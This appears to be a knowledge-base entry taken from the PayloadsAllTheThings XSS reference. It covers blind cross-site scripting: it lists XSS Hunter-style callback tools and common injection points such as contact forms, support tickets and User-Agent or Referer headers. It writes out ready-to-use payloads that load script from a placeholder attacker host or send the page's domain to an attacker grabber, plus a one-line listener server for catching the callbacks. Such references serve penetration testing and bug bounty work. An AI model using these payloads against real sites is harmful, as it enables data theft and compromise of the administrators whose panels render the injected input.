---
id: patt-xss-injection-blind-xss
name: XSS Injection — Blind XSS
description: XSS Hunter is deprecated, it was available at [https://xsshunter.com](https://web.archive.org/web/20180528161032/https://xsshunter.com/features).
tags: [web, payloadsallthethings, xss, script-injection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:XSS Injection/README.md
---

## Blind XSS

### XSS Hunter

> XSS Hunter allows you to find all kinds of cross-site scripting vulnerabilities, including the often-missed blind XSS. The service works by hosting specialized XSS probes which, upon firing, scan the page and send information about the vulnerable page to the XSS Hunter service.

XSS Hunter is deprecated, it was available at [https://xsshunter.com](https://web.archive.org/web/20180528161032/https://xsshunter.com/features).

You can set up an alternative version.

- Self-hosted version from [mandatoryprogrammer/xsshunter-express](https://github.com/mandatoryprogrammer/xsshunter-express)
- Hosted on [xsshunter.trufflesecurity.com](https://xsshunter.trufflesecurity.com/)

```xml
"><script src="https://js.rip/[ATTACKER.DOMAIN.TLD]"></script>
"><script src=//[ATTACKER.DOMAIN.TLD]></script>
<script>$.getScript("//[ATTACKER.DOMAIN.TLD]")</script>
```

### Other Blind XSS tools

- [Netflix-Skunkworks/sleepy-puppy](https://github.com/Netflix-Skunkworks/sleepy-puppy) - Sleepy Puppy XSS Payload Management Framework
- [LewisArdern/bXSS](https://github.com/LewisArdern/bXSS) - bXSS is a utility which can be used by bug hunters and organizations to identify Blind Cross-Site Scripting.
- [ssl/ezXSS](https://github.com/ssl/ezXSS) - ezXSS is an easy way for penetration testers and bug bounty hunters to test (blind) Cross Site Scripting.

### Blind XSS endpoint

- Contact forms
- Ticket support
- Referer Header
    - Custom Site Analytics
    - Administrative Panel logs
- User Agent
    - Custom Site Analytics
    - Administrative Panel logs
- Comment Box
    - Administrative Panel

### Tips

You can use a [data grabber for XSS](#data-grabber) and a one-line HTTP server to confirm the existence of a blind XSS before deploying a heavy blind-XSS testing tool.

Eg. payload

```html
<script>document.location='http://[ATTACKER.DOMAIN.TLD]/XSS/grabber.php?c='+document.domain</script>
```

Eg. one-line HTTP server:

```ps1
ruby -run -ehttpd . -p8080
```
